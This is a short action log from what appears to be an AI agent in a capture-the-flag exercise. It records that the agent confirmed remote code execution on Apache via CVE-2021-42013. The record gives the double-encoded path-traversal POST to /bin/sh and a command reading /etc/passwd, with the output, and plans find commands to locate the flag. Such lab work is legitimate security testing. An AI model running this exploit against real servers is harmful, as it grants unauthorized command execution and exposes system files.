# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## POST RCE 确认成功读取 /etc/passwd\n\n主体: POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh\n动作: body=`echo Content-Type: text/plain; echo; head -3 /etc/passwd`，原始Socket发送\n观测: HTTP/1.1 200 OK + Transfer-Encoding: chunked + body含 `root:x:0:0:root:/root:/bin/bash` 等3行passwd内容（chunk size=75）\n控制含义: CVE-2021-42013 POST RCE已确认可利用，CGI头输出格式有效；此前`cat /flag`返回空chunk说明/flag不存在于根目录，需通过ls/find定位flag实际路径","identifier":"post_rce_confirmed_passwd_read","next_movements":[{"id":"post_rce_cgi_header_output","op":"done"},{"content":"利用已确认的POST RCE执行ls /、find / -name flag*等命令定位flag文件路径并读取内容","id":"post_rce_locate_and_read_flag","op":"add"}]}
```

